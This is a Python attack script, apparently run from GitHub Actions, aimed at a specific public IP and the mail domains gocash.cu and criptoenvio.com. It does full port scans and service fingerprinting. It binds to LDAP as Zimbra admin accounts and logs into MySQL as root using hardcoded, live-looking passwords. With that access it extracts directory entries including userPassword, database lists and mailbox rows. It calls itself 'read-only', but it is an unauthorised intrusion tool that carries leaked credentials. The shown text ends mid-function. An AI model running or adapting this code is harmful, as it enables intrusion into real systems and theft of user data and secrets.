#!/usr/bin/env python3
"""R28: 152.206.50.110 degraded-state non-HTTP service rescan from GitHub Actions ubuntu-latest (Azure egress).
Phases:
 0 egress + reachability wait (25/443/80)
 1 MUST-list multi-pass connect scan (44 ports, 6 passes)
 2 full 1-65535 connect pass (timeout 1.5 conc 400) + pass2 non-open (timeout 2.0)
 3 extra passes 1-10240 (2x timeout 2.0 conc 500)
 4 vote-confirm candidates (5 votes each)
 5 fingerprint open ports: banner, TLS (no-SNI + SNIs), HTTP, LDAP rootDSE/bind/search (read-only),
   MySQL read-only SHOW DATABASES (pure-python mysql_native_password), memcached/redis/imap/pop/smtp/lmtp banners
 6 post-scan liveness check
Read-only. No writes, no auth brute force (<=3 attempts/account)."""
import os, sys, json, socket, ssl, time, hashlib, random, asyncio, struct, base64, traceback

IP = "152.206.50.110"
OUT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "out")
os.makedirs(OUT, exist_ok=True)
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

LDAP_PW = "v4v8Jj48k8"
LDAP_BINDS = [
    ("uid=zimbra,cn=admins,cn=zimbra", LDAP_PW),
    ("uid=zmpostfix,cn=appaccts,cn=zimbra", LDAP_PW),
]
MYSQL_CREDS = [
    ("root", "dDm36S2gDD4iRg7qLqnn9uib6_VPJbm"),
    ("zimbra", "bo62Vvt5EownZWEipliyL3g5JR9z"),
]
MUST = [21, 22, 23, 53, 80, 110, 143, 389, 443, 445, 465, 587, 636, 993, 995, 1433, 1521, 3000,
        3306, 5000, 5222, 5269, 5270, 5432, 6379, 7025, 7026, 7071, 7072, 7073, 8080, 8081, 8443,
        8888, 10024, 10025, 10026, 10027, 10028, 11211, 27017]
# extra well-known service ports given extra votes (top-2000-ish core)
EXTRA_PORTS = sorted(set(MUST + [
    7, 9, 13, 17, 19, 26, 37, 49, 70, 79, 81, 88, 106, 111, 113, 119, 135, 139, 144, 179, 199,
    427, 444, 513, 514, 515, 543, 544, 548, 554, 631, 646, 873, 990, 1025, 1026, 1027, 1028, 1029,
    1080, 1110, 1434, 1701, 1720, 1723, 1755, 1883, 1900, 2000, 2001, 2049, 2121, 2181, 2222, 2375,
    2376, 2404, 2480, 2717, 3001, 3128, 3260, 3268, 3269, 3389, 3690, 3986, 4000, 4040, 4369, 4505,
    4506, 4899, 5001, 5009, 5022, 5051, 5060, 5061, 5101, 5190, 5353, 5357, 5433, 5555, 5601, 5666,
    5672, 5800, 5900, 5901, 5984, 6000, 6001, 6379, 6443, 6646, 6666, 6881, 7001, 7002, 7070, 7080,
    7143, 7443, 7474, 8000, 8008, 8009, 8010, 8020, 8030, 8042, 8069, 8161, 8181, 8200, 8291, 8300,
    8301, 8302, 8500, 8501, 8600, 8761, 8834, 8880, 8883, 8983, 9000, 9001, 9042, 9060, 9090, 9091,
    9092, 9100, 9200, 9300, 9418, 9443, 9500, 9990, 9999, 10000, 10001, 10051, 10443, 11214, 15672,
    16379, 18080, 19132, 20000, 25565, 28017, 32768, 32770, 49152, 49153, 49154, 49155, 49156, 49157,
]))

S = {"start": time.strftime("%FT%TZ", time.gmtime()), "ip": IP, "host": socket.gethostname()}


def log(*a, **k):
    print(*a, flush=True)


def ts():
    return time.strftime("%FT%TZ", time.gmtime())


def save(name, obj):
    p = os.path.join(OUT, name)
    tmp = p + ".tmp"
    with open(tmp, "w") as f:
        json.dump(obj, f, indent=1, ensure_ascii=False)
    os.replace(tmp, p)
    log("[saved]", name)
    try:
        with open(os.path.join(OUT, "summary.json"), "w") as f:
            json.dump(S, f, indent=1, ensure_ascii=False)
    except Exception:
        pass


def sha(b, n=12):
    return hashlib.sha256(b).hexdigest()[:n]


# ---------------- TCP helpers ----------------
def tcp_once(port, timeout=5.0):
    t0 = time.time()
    s = None
    try:
        s = socket.create_connection((IP, port), timeout=timeout)
        return round(time.time() - t0, 3)
    except Exception:
        return None
    finally:
        try:
            if s:
                s.close()
        except Exception:
            pass


def wait_alive(max_wait=240, ports=(25, 443, 80), interval=10):
    t0 = time.time()
    while time.time() - t0 < max_wait:
        r = {p: tcp_once(p, 4.0) for p in ports}
        log("  alive check", r, flush=True)
        if any(v is not None for v in r.values()):
            return r
        time.sleep(interval)
    return None


async def _scan(ports, timeout, conc):
    openp, refused = [], []
    errors = {}
    sem = asyncio.Semaphore(conc)

    async def one(p):
        async with sem:
            try:
                r, w = await asyncio.wait_for(asyncio.open_connection(IP, p), timeout)
                openp.append(p)
                try:
                    w.close()
                    await asyncio.wait_for(w.wait_closed(), 0.2)
                except Exception:
                    pass
            except asyncio.TimeoutError:
                pass
            except ConnectionRefusedError:
                refused.append(p)
            except OSError as e:
                errors[str(e)] = errors.get(str(e), 0) + 1

    B = 4000
    for i in range(0, len(ports), B):
        chunk = ports[i:i + B]
        await asyncio.gather(*[one(p) for p in chunk])
        await asyncio.sleep(0.02)
    return sorted(set(openp)), sorted(set(refused)), errors


def scan_pass(tag, ports, timeout, conc, votes):
    t0 = time.time()
    openp, refused, errors = asyncio.run(_scan(ports, timeout, conc))
    for p in openp:
        votes[p] = votes.get(p, 0) + 1
    el = round(time.time() - t0, 1)
    log("[%s] ports=%d open=%s refused=%d err=%s el=%ss" % (tag, len(ports), openp[:60], len(refused), errors, el), flush=True)
    return {"tag": tag, "n_ports": len(ports), "timeout": timeout, "conc": conc, "open": openp,
            "refused_count": len(refused), "refused_sample": refused[:100], "errors": errors, "elapsed": el, "ts": ts()}


# ---------------- raw protocol helpers ----------------
def recv_until(s, deadline, maxb=262144, stop=None):
    buf = b""
    while time.time() < deadline and len(buf) < maxb:
        try:
            s.settimeout(max(0.05, min(2.0, deadline - time.time())))
            d = s.recv(8192)
            if not d:
                break
            buf += d
            if stop and stop(buf):
                break
        except socket.timeout:
            if stop:
                continue
            break
        except Exception:
            break
    return buf


def tcp_banner(port, timeout=4.0, send=None, wait=4.0):
    r = {"port": port, "ts": ts()}
    s = None
    t0 = time.time()
    try:
        s = socket.create_connection((IP, port), timeout=timeout)
        r["connect_s"] = round(time.time() - t0, 3)
        if send is not None:
            s.sendall(send)
            r["sent"] = send[:200].decode("latin1", "replace")
        d = recv_until(s, time.time() + wait, 65536)
        r["recv_len"] = len(d)
        r["recv"] = d[:2000].decode("latin1", "replace")
        r["recv_hex"] = d[:200].hex()
    except Exception as e:
        r["err"] = repr(e)
    finally:
        try:
            if s:
                s.close()
        except Exception:
            pass
    r["elapsed"] = round(time.time() - t0, 2)
    return r


def tls_probe(port, sni, timeout=7.0):
    """TLS handshake with given SNI (None = no SNI). Returns cert info."""
    r = {"port": port, "sni": sni, "ts": ts()}
    t0 = time.time()
    try:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        # be liberal with older servers
        try:
            ctx.set_ciphers("DEFAULT:@SECLEVEL=0")
        except Exception:
            pass
        raw = socket.create_connection((IP, port), timeout=timeout)
        raw.settimeout(timeout)
        with ctx.wrap_socket(raw, server_hostname=sni) as ss:
            r["ok"] = True
            r["tls_version"] = ss.version()
            c = ss.cipher()
            r["cipher"] = c[0] if c else None
            der = ss.getpeercert(binary_form=True)
            r["cert_sha256"] = hashlib.sha256(der).hexdigest() if der else None
            r["cert_der_len"] = len(der) if der else 0
            try:
                cert = ss.getpeercert()
                r["subject"] = cert.get("subject")
                r["issuer"] = cert.get("issuer")
                r["san"] = cert.get("subjectAltName")
                r["notBefore"] = cert.get("notBefore")
                r["notAfter"] = cert.get("notAfter")
            except Exception as e:
                r["cert_parse_err"] = repr(e)
            # try HTTP over TLS quickly
            try:
                ss.settimeout(3.0)
                ss.sendall(b"GET / HTTP/1.1\r\nHost: " + (sni or "mail.gocash.cu").encode() + b"\r\nUser-Agent: " + UA.encode() + b"\r\nConnection: close\r\n\r\n")
                d = recv_until(ss, time.time() + 3.0, 32768)
                if d:
                    r["http_tls"] = d[:500].decode("latin1", "replace")
            except Exception as e:
                r["http_tls_err"] = repr(e)
    except Exception as e:
        r["ok"] = False
        r["err"] = repr(e)
    r["ms"] = int((time.time() - t0) * 1000)
    return r


def http_probe(port, host, path="/", tls=False, timeout=5.0, method="GET", extra=None):
    r = {"port": port, "host": host, "path": path, "tls": tls, "method": method}
    t0 = time.time()
    s = None
    try:
        raw = socket.create_connection((IP, port), timeout=timeout)
        raw.settimeout(timeout)
        if tls:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            s = ctx.wrap_socket(raw, server_hostname=(host or None))
        else:
            s = raw
        lines = ["%s %s HTTP/1.1" % (method, path)]
        if host:
            lines.append("Host: " + host)
        lines.append("User-Agent: " + UA)
        lines.append("Accept: */*")
        lines.append("Connection: close")
        for k, v in (extra or {}).items():
            lines.append("%s: %s" % (k, v))
        s.sendall(("\r\n".join(lines) + "\r\n\r\n").encode())
        d = recv_until(s, time.time() + timeout, 262144)
        head, _, body = d.partition(b"\r\n\r\n")
        hl = head.split(b"\r\n")
        r["status"] = hl[0].decode("latin1", "replace") if hl else ""
        hd = {}
        for l in hl[1:]:
            if b":" in l:
                k, v = l.split(b":", 1)
                hd[k.strip().decode("latin1", "replace").lower()] = v.strip().decode("latin1", "replace")
        r["headers"] = hd
        r["body_len"] = len(body)
        r["body_sha"] = hashlib.sha256(body).hexdigest()[:16]
        r["body_prelude"] = body[:300].decode("latin1", "replace")
    except Exception as e:
        r["err"] = repr(e)
    r["elapsed"] = round(time.time() - t0, 2)
    return r


# ---------------- minimal BER / LDAP ----------------
def ber_len(n):
    if n < 128:
        return bytes([n])
    b = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return bytes([0x80 | len(b)]) + b


def tlv(tag, val):
    return bytes([tag]) + ber_len(len(val)) + val


def ber_int(n, tag=0x02):
    if n == 0:
        return tlv(tag, b"\x00")
    b = n.to_bytes((n.bit_length() + 8) // 8, "big", signed=True)
    return tlv(tag, b)


def ber_enum(n, tag=0x0A):
    if n == 0:
        return tlv(tag, b"\x00")
    return tlv(tag, n.to_bytes(max(1, (n.bit_length() + 7) // 8), "big"))


def ldap_msg(mid, op):
    return tlv(0x30, ber_int(mid) + op)


def ldap_bind(mid, dn, pw):
    body = ber_int(3) + tlv(0x04, dn.encode()) + tlv(0x80, pw.encode())
    return ldap_msg(mid, tlv(0x60, body))


def ldap_search(mid, base, filt, attrs, scope=2, size=200, timelimit=15):
    body = (tlv(0x04, base.encode()) + ber_enum(scope) + ber_enum(0) + ber_int(size) + ber_int(timelimit)
            + tlv(0x01, b"\x00") + filt + tlv(0x30, b"".join(tlv(0x04, a.encode()) for a in attrs)))
    return ldap_msg(mid, tlv(0x63, body))


def f_present(attr):
    return tlv(0x87, attr.encode())


def f_eq(attr, val):
    return tlv(0xA3, tlv(0x04, attr.encode()) + tlv(0x04, val.encode()))


def f_and(*fs):
    return tlv(0xA0, b"".join(fs))


def parse_tlv(buf, i=0):
    if i + 2 > len(buf):
        return None
    tag = buf[i]
    i += 1
    l = buf[i]
    i += 1
    if l & 0x80:
        n = l & 0x7F
        if i + n > len(buf):
            return None
        l = int.from_bytes(buf[i:i + n], "big")
        i += n
    if i + l > len(buf):
        return None
    return tag, buf[i:i + l], i + l


def ldap_msg_complete_len(buf):
    if len(buf) < 2:
        return None
    l = buf[1]
    if l & 0x80:
        n = l & 0x7F
        if len(buf) < 2 + n:
            return None
        total = 2 + n + int.from_bytes(buf[2:2 + n], "big")
    else:
        total = 2 + l
    return total


def decode_attr_vals(vals_set):
    out = []
    i = 0
    while i < len(vals_set):
        t = parse_tlv(vals_set, i)
        if not t:
            break
        tag, val, i = t
        try:
            s = val.decode("utf-8")
        except Exception:
            s = "base64:" + base64.b64encode(val).decode()
        out.append(s)
    return out


def parse_ldap_messages(data):
    msgs = []
    i = 0
    while i < len(data):
        t = parse_tlv(data, i)
        if not t:
            break
        _, mval, i = t
        t2 = parse_tlv(mval, 0)
        if not t2:
            break
        _, midv, j = t2
        mid = int.from_bytes(midv, "big") if midv else 0
        t3 = parse_tlv(mval, j)
        if not t3:
            break
        optag, opval, _ = t3
        m = {"msgid": mid, "op": optag}
        if optag == 0x61:  # BindResponse
            t4 = parse_tlv(opval, 0)
            t5 = parse_tlv(opval, t4[2]) if t4 else None
            t6 = parse_tlv(opval, t5[2]) if t5 else None
            m["result"] = int.from_bytes(t4[1], "big") if t4 else None
            m["matchedDN"] = t5[1].decode("latin1", "replace") if t5 else None
            m["diag"] = t6[1].decode("latin1", "replace") if t6 else None
        elif optag == 0x64:  # SearchResultEntry
            t4 = parse_tlv(opval, 0)
            dn = t4[1].decode("utf-8", "replace") if t4 else ""
            attrs = {}
            t5 = parse_tlv(opval, t4[2]) if t4 else None
            if t5 and t5[0] == 0x30:
                k = 0
                while k < len(t5[1]):
                    pa = parse_tlv(t5[1], k)
                    if not pa:
                        break
                    k = pa[2]
                    nt = parse_tlv(pa[1], 0)
                    vt = parse_tlv(pa[1], nt[2]) if nt else None
                    if nt and vt:
                        name = nt[1].decode("utf-8", "replace")
                        attrs[name] = decode_attr_vals(vt[1])
            m["dn"] = dn
            m["attrs"] = attrs
        elif optag == 0x65:  # SearchResultDone
            t4 = parse_tlv(opval, 0)
            t5 = parse_tlv(opval, t4[2]) if t4 else None
            t6 = parse_tlv(opval, t5[2]) if t5 else None
            m["result"] = int.from_bytes(t4[1], "big") if t4 else None
            m["matchedDN"] = t5[1].decode("latin1", "replace") if t5 else None
            m["diag"] = t6[1].decode("latin1", "replace") if t6 else None
        msgs.append(m)
    return msgs


def ldap_exchange(port, payload, timeout=8.0, tls=False, sni=None):
    """Send one LDAP message, read until SearchResultDone/BindResponse. Returns (msgs, raw_info)."""
    s = None
    info = {}
    try:
        raw = socket.create_connection((IP, port), timeout=timeout)
        raw.settimeout(timeout)
        if tls:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            s = ctx.wrap_socket(raw, server_hostname=sni)
        else:
            s = raw
        s.sendall(payload)
        buf = b""
        allmsgs = []
        deadline = time.time() + timeout
        while time.time() < deadline:
            total = ldap_msg_complete_len(buf)
            if total is not None and len(buf) >= total:
                msgs = parse_ldap_messages(buf[:total])
                allmsgs.extend(msgs)
                buf = buf[total:]
                if any(m["op"] in (0x61, 0x65) for m in msgs):
                    break
                continue
            s.settimeout(max(0.1, deadline - time.time()))
            try:
                d = s.recv(65536)
            except socket.timeout:
                break
            if not d:
                break
            buf += d
        info["n_msgs"] = len(allmsgs)
        info["raw_bytes"] = len(buf)
        return allmsgs, info
    except Exception as e:
        info["err"] = repr(e)
        return [], info
    finally:
        try:
            if s:
                s.close()
        except Exception:
            pass


SEARCH_ATTRS = ["uid", "cn", "mail", "zimbraMailDeliveryAddress", "zimbraMailAlias", "zimbraMailStatus",
                "zimbraIsAdminAccount", "zimbraIsSystemAccount", "zimbraPasswordModifiedTime", "userPassword",
                "objectClass", "description", "zimbraMailQuota", "displayName", "sn", "givenName"]


def ldap_full(port, tls=False, sni=None):
    res = {"port": port, "tls": tls, "sni": sni, "ts": ts(), "binds": [], "searches": []}
    # rootDSE anonymous
    msgs, info = ldap_exchange(port, ldap_search(1, "", f_present("objectClass"), ["*", "+"], scope=0, size=5), timeout=8.0, tls=tls, sni=sni)
    rd = [m for m in msgs if m["op"] == 0x64]
    res["rootdse"] = {"info": info, "dn": rd[0]["dn"] if rd else None, "attrs": rd[0]["attrs"] if rd else None,
                      "done": [m for m in msgs if m["op"] == 0x65]}
    # bind attempts (<=2 accounts)
    good_bind = None
    for i, (dn, pw) in enumerate(LDAP_BINDS):
        msgs, info = ldap_exchange(port, ldap_bind(10 + i, dn, pw), timeout=8.0, tls=tls, sni=sni)
        br = [m for m in msgs if m["op"] == 0x61]
        entry = {"dn": dn, "info": info, "result": br[0].get("result") if br else None,
                 "diag": br[0].get("diag") if br else None}
        res["binds"].append(entry)
        if br and br[0].get("result") == 0 and good_bind is None:
            good_bind = (dn, pw)
    res["bind_ok"] = good_bind[0] if good_bind else None
    if good_bind:
        # open a fresh connection for searches using the same working bind
        bases = [("", 2, f_and(f_eq("objectClass", "zimbraAccount"))),
                 ("cn=zimbra", 2, f_and(f_eq("objectClass", "zimbraAccount"))),
                 ("cn=admins,cn=zimbra", 1, f_present("objectClass")),
                 ("cn=appaccts,cn=zimbra", 1, f_present("objectClass")),
                 ("dc=gocash,dc=cu", 2, f_present("objectClass")),
                 ("cn=gocash.cu,cn=domains,cn=zimbra", 1, f_present("objectClass")),
                 ("cn=domains,cn=zimbra", 1, f_present("objectClass")),
                 ("dc=criptoenvio,dc=com", 2, f_present("objectClass")),
                 ("dc=mibilletera,dc=cu", 2, f_present("objectClass")),
                 ("dc=criptoenvio,dc=info", 2, f_present("objectClass"))]
        for bi, (base, scope, filt) in enumerate(bases):
            # bind+search on one connection
            s = None
            sr = {"base": base, "scope": scope, "ts": ts()}
            try:
                raw = socket.create_connection((IP, port), timeout=10)
                raw.settimeout(10)
                if tls:
                    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
                    ctx.check_hostname = False
                    ctx.verify_mode = ssl.CERT_NONE
                    s = ctx.wrap_socket(raw, server_hostname=sni)
                else:
                    s = raw
                s.sendall(ldap_bind(20, good_bind[0], good_bind[1]))
                b = recv_ldap_msgs(s, 8.0)
                s.sendall(ldap_search(21, base, filt, SEARCH_ATTRS, scope=scope, size=300, timelimit=10))
                ms = recv_ldap_msgs(s, 12.0)
                entries = [m for m in ms if m["op"] == 0x64]
                done = [m for m in ms if m["op"] == 0x65]
                sr["result"] = done[0].get("result") if done else None
                sr["diag"] = done[0].get("diag") if done else None
                sr["n_entries"] = len(entries)
                sr["entries"] = [{"dn": m["dn"], "attrs": m["attrs"]} for m in entries[:150]]
                if len(entries) > 150:
                    sr["entries_truncated"] = len(entries) - 150
            except Exception as e:
                sr["err"] = repr(e)
            finally:
                try:
                    if s:
                        s.close()
                except Exception:
                    pass
            res["searches"].append(sr)
            log("  ldap search", base, "entries=", sr.get("n_entries"), "result=", sr.get("result"), sr.get("err", ""), flush=True)
    return res


def recv_ldap_msgs(s, timeout):
    buf = b""
    msgs = []
    deadline = time.time() + timeout
    while time.time() < deadline:
        total = ldap_msg_complete_len(buf)
        if total is not None and len(buf) >= total:
            ms = parse_ldap_messages(buf[:total])
            msgs.extend(ms)
            buf = buf[total:]
            if any(m["op"] in (0x61, 0x65) for m in ms):
                break
            continue
        s.settimeout(max(0.1, deadline - time.time()))
        try:
            d = s.recv(65536)
        except socket.timeout:
            break
        if not d:
            break
        buf += d
    return msgs


# ---------------- minimal MySQL (mysql_native_password) ----------------
def _lenenc(b, i):
    v = b[i]
    i += 1
    if v < 0xFB:
        return v, i
    if v == 0xFC:
        return int.from_bytes(b[i:i + 2], "little"), i + 2
    if v == 0xFD:
        return int.from_bytes(b[i:i + 3], "little"), i + 3
    if v == 0xFE:
        return int.from_bytes(b[i:i + 8], "little"), i + 8
    return None, i


def _lenenc_int(n):
    if n < 251:
        return bytes([n])
    if n < 65536:
        return b"\xfc" + n.to_bytes(2, "little")
    if n < 16777216:
        return b"\xfd" + n.to_bytes(3, "little")
    return b"\xfe" + n.to_bytes(8, "little")


def _read_pkt(s):
    hdr = b""
    while len(hdr) < 4:
        d = s.recv(4 - len(hdr))
        if not d:
            raise EOFError("conn closed")
        hdr += d
    ln = int.from_bytes(hdr[:3], "little")
    buf = b""
    while len(buf) < ln:
        d = s.recv(ln - len(buf))
        if not d:
            raise EOFError("conn closed mid pkt")
        buf += d
    return hdr[3], buf


def _write_pkt(s, seq, payload):
    s.sendall(len(payload).to_bytes(3, "little") + bytes([seq]) + payload)


def mysql_connect(port, user, pw, db=None, timeout=8.0):
    r = {"user": user, "db": db}
    s = None
    try:
        s = socket.create_connection((IP, port), timeout=timeout)
        s.settimeout(timeout)
        seq, gre = _read_pkt(s)
        i = 1
        j = gre.index(b"\x00", i)
        r["server_version"] = gre[i:j].decode("latin1", "replace")
        i = j + 1
        r["conn_id"] = int.from_bytes(gre[i:i + 4], "little")
        i += 4
        p1 = gre[i:i + 8]
        i += 8 + 1
        cap_lo = int.from_bytes(gre[i:i + 2], "little")
        i += 2
        r["charset"] = gre[i]
        i += 1 + 2
        cap_hi = int.from_bytes(gre[i:i + 2], "little")
        i += 2
        caps = cap_lo | (cap_hi << 16)
        r["caps"] = hex(caps)
        auth_len = gre[i]
        i += 1 + 10
        n2 = max(13, auth_len - 8)
        p2 = gre[i:i + n2]
        i += n2
        r["auth_plugin"] = gre[i:].split(b"\x00")[0].decode("latin1", "replace")
        scramble = (p1 + p2)[:12]
        # native password auth
        h1 = hashlib.sha1(pw.encode()).digest()
        h2 = hashlib.sha1(h1).digest()
        h3 = hashlib.sha1(scramble + h2).digest()
        auth = bytes(a ^ b for a, b in zip(h1, h3)) if pw else b""
        CLIENT_LONG_PASSWORD = 1
        CLIENT_LONG_FLAG = 4
        CLIENT_CONNECT_WITH_DB = 8
        CLIENT_PROTOCOL_41 = 0x200
        CLIENT_TRANSACTIONS = 0x2000
        CLIENT_SECURE_CONNECTION = 0x8000
        CLIENT_PLUGIN_AUTH = 0x80000
        cflags = CLIENT_LONG_PASSWORD | CLIENT_LONG_FLAG | CLIENT_PROTOCOL_41 | CLIENT_TRANSACTIONS | CLIENT_SECURE_CONNECTION | CLIENT_PLUGIN_AUTH
        if db:
            cflags |= CLIENT_CONNECT_WITH_DB
        payload = cflags.to_bytes(4, "little") + (16777216).to_bytes(4, "little") + b"\x21" + b"\x00" * 23
        payload += user.encode() + b"\x00" + bytes([len(auth)]) + auth
        if db:
            payload += db.encode() + b"\x00"
        payload += b"mysql_native_password\x00"
        _write_pkt(s, 1, payload)
        seq, resp = _read_pkt(s)
        if resp and resp[0] == 0xFE and len(resp) > 1:
            # auth switch request
            plugin, _, data = resp[1:].partition(b"\x00")
            plugin = plugin.decode("latin1", "replace")
            scr = data.rstrip(b"\x00")[:20]
            r["auth_switch"] = plugin
            if plugin == "mysql_native_password":
                h1 = hashlib.sha1(pw.encode()).digest()
                h2 = hashlib.sha1(h1).digest()
                h3 = hashlib.sha1(scr[:20] + h2).digest()
                auth = bytes(a ^ b for a, b in zip(h1, h3))
                _write_pkt(s, seq + 1, auth)
                seq, resp = _read_pkt(s)
        if resp[0] == 0xFF:
            code = int.from_bytes(resp[1:3], "little")
            msg = resp[3:].decode("latin1", "replace")
            r["err"] = {"code": code, "msg": msg[:300]}
            s.close()
            return r, None
        if resp[0] == 0x00:
            r["ok"] = True
            r["conn"] = s
            return r, s
        r["resp_hex"] = resp[:80].hex()
        s.close()
        return r, None
    except Exception as e:
        r["err"] = repr(e)
        try:
            if s:
                s.close()
        except Exception:
            pass
        return r, None


def mysql_query(s, sql):
    try:
        _write_pkt(s, 0, b"\x03" + sql.encode())
        seq, p = _read_pkt(s)
        if p[0] == 0xFF:
            return {"err": int.from_bytes(p[1:3], "little"), "msg": p[3:].decode("latin1", "replace")[:300]}
        if p[0] == 0x00:
            return {"ok": True, "affected": "?"}
        ncols, _ = _lenenc(p, 1)
        cols = []
        for _ in range(ncols):
            seq, cp = _read_pkt(s)
            # column definition: lenenc catalog, schema, table, org_table, name, org_name
            i = 0
            vals = []
            for _k in range(6):
                l, i = _lenenc(cp, i)
                vals.append(cp[i:i + l].decode("latin1", "replace"))
                i += l
            cols.append(vals[4])
        seq, e = _read_pkt(s)  # EOF after cols
        rows = []
        while True:
            seq, rp = _read_pkt(s)
            if rp[0] == 0xFE and len(rp) < 9:
                break
            if rp[0] == 0xFF:
                break
            i = 0
            row = []
            for _ in range(ncols):
                if rp[i] == 0xFB:
                    row.append(None)
                    i += 1
                else:
                    l, i = _lenenc(rp, i)
                    row.append(rp[i:i + l].decode("utf-8", "replace"))
                    i += l
            rows.append(row)
            if len(rows) >= 300:
                break
        return {"cols": cols, "rows": rows, "n": len(rows)}
    except Exception as e:
        return {"err": repr(e)}


def mysql_full(port):
    res = {"port": port, "ts": ts(), "attempts": []}
    for user, pw in MYSQL_CREDS:
        r, conn = mysql_connect(port, user, pw)
        ent = {"connect": r}
        if conn:
            ent["databases"] = mysql_query(conn, "SHOW DATABASES")
            try:
                dbs = [x[0] for x in (ent["databases"].get("rows") or [])]
                ent["db_list"] = dbs
                if "zimbra" in dbs:
                    ent["zimbra_tables"] = mysql_query(conn, "SHOW TABLES FROM zimbra")
                    ent["mailbox_count"] = mysql_query(conn, "SELECT COUNT(*) FROM zimbra.mailbox")
                    ent["mailbox_sample"] = mysql_query(conn, "SELECT id, group_id, account_id, comment FROM zimbra.mailbox LIMIT 30")
            except Exception as e:
                ent["post_err"] = repr(e)
            try:
                conn.close()
            except Exception:
                pass
        res["attempts"].append(ent)
    return res


# ---------------- port fingerprint dispatch ----------------
def fingerprint(port):
    log("== fingerprint port", port, flush=True)
    r = {"port": port, "ts": ts()}
    try:
        # 1 passive banner
        r["banner"] = tcp_banner(port, timeout=4.0, wait=2.5)
    except Exception as e:
        r["banner_err"] = repr(e)

    is_http_like = port in (80, 8080, 8081, 8000, 8008, 8888, 7070, 3000, 5000, 7071, 7072, 7073, 8443, 9090, 9000, 10000, 10443,
                            6071, 6072, 6073, 9071, 8742, 8743, 8090, 8188, 8735, 7026, 20000)
    is_tls_like = port in (443, 465, 636, 993, 995, 8443, 7071, 8883, 9443, 10443, 3269, 7222, 7022, 6071, 9071, 8743)

    # 2 TLS probes
    tls_list = []
    if is_tls_like or is_http_like:
        snis = [None, "mail.gocash.cu", "webmail.gocash.cu", "criptoenvio.com"]
        for sni in snis:
            tp = tls_probe(port, sni, timeout=6.0)
            tls_list.append(tp)
            if not tp.get("ok") and sni is not None and not any(x.get("ok") for x in tls_list):
                # try only 2 SNIs if nothing works
                if sni == "mail.gocash.cu":
                    continue
    r["tls"] = tls_list

    # 3 service-specific
    if port in (389, 636):
        try:
            r["ldap"] = ldap_full(port, tls=(port == 636), sni=("mail.gocash.cu" if port == 636 else None))
        except Exception as e:
            r["ldap_err"] = repr(e) + "\n" + traceback.format_exc()[:500]
    if port in (3306, 7306, 33060):
        try:
            r["mysql"] = mysql_full(port)
        except Exception as e:
            r["mysql_err"] = repr(e)
    if port in (25, 587, 10025, 10026, 10028):
        try:
            r["smtp_ehlo"] = tcp_banner(port, timeout=4.0, send=b"EHLO r28probe.example.net\r\n", wait=3.0)
        except Exception as e:
            r["smtp_err"] = repr(e)
    if port in (10024, 10027):
        try:
            r["amavis_banner"] = tcp_banner(port, timeout=4.0, wait=2.5)
        except Exception as e:
            r["amavis_err"] = repr(e)
    if port == 7025:
        try:
            r["lmtp_ehlo"] = tcp_banner(port, timeout=4.0, send=b"LHLO r28probe.example.net\r\n", wait=2.5)
        except Exception as e:
            r["lmtp_err"] = repr(e)
    if port in (143, 110):
        try:
            r["plain_ehlo"] = tcp_banner(port, timeout=4.0, wait=2.5)
        except Exception as e:
            r["plain_err"] = repr(e)
    if port == 11211:
        try:
            r["memcached_version"] = tcp_banner(port, timeout=4.0, send=b"version\r\n", wait=2.0)
            r["memcached_stats"] = tcp_banner(port, timeout=4.0, send=b"stats\r\n", wait=2.0)
        except Exception as e:
            r["mc_err"] = repr(e)
    if port == 6379:
        try:
            r["redis_ping"] = tcp_banner(port, timeout=4.0, send=b"PING\r\n", wait=2.0)
            r["redis_info"] = tcp_banner(port, timeout=4.0, send=b"INFO server\r\n", wait=2.0)
        except Exception as e:
            r["redis_err"] = repr(e)
    if port == 5432:
        try:
            r["pg_ssl"] = tcp_banner(port, timeout=4.0, send=struct.pack(">II", 8, 80877103), wait=2.0)
        except Exception as e:
            r["pg_err"] = repr(e)
    if port == 5222:
        try:
            r["xmpp"] = tcp_banner(port, timeout=4.0, send=b"<stream:stream to='gocash.cu' xmlns='jabber:client' xmlns:stream='http://etherx.jabber.org/streams' version='1.0'>", wait=2.5)
        except Exception as e:
            r["xmpp_err"] = repr(e)
    if port == 53:
        try:
            q = struct.pack(">HHHHHH", 0x2828, 0x0100, 1, 0, 0, 0) + b"\x07version\x04bind\x00" + struct.pack(">HH", 16, 3)
            r["dns_tcp"] = tcp_banner(port, timeout=4.0, send=struct.pack(">H", len(q)) + q, wait=2.5)
        except Exception as e:
            r["dns_err"] = repr(e)

    # 4 HTTP probes
    if (is_http_like or is_tls_like) and port not in (25, 587, 465, 389, 636, 3306, 5432, 6379, 11211, 27017):
        hp = {}
        # decide plain vs tls
        first = http_probe(port, "criptoenvio.com", "/", tls=False, timeout=5.0)
        mode_tls = False
        if not (first.get("status") or "").startswith("HTTP/"):
            # try with tls if tls handshake was ok
            if any(t.get("ok") for t in tls_list):
                f2 = http_probe(port, "mail.gocash.cu", "/", tls=True, timeout=5.0)
                if (f2.get("status") or "").startswith("HTTP/"):
                    mode_tls = True
                    first = f2
        hp["mode"] = "tls" if mode_tls else "plain"
        hp["first"] = first
        for path in ("/service/", "/debug/pprof/", "/metrics", "/login", "/service/localconfig.xml"):
            rr = http_probe(port, "mail.gocash.cu", path, tls=mode_tls, timeout=4.0)
            hp["mail.gocash.cu|" + path] = {"status": rr.get("status"), "len": rr.get("body_len"), "sha": rr.get("body_sha"),
                                             "server": (rr.get("headers") or {}).get("server"), "pre": (rr.get("body_prelude") or "")[:160], "err": rr.get("err")}
        for host in ("criptoenvio.com", "127.0.0.1", "localhost"):
            rr = http_probe(port, host, "/", tls=mode_tls, timeout=4.0)
            hp[host + "|/"] = {"status": rr.get("status"), "len": rr.get("body_len"), "sha": rr.get("body_sha"),
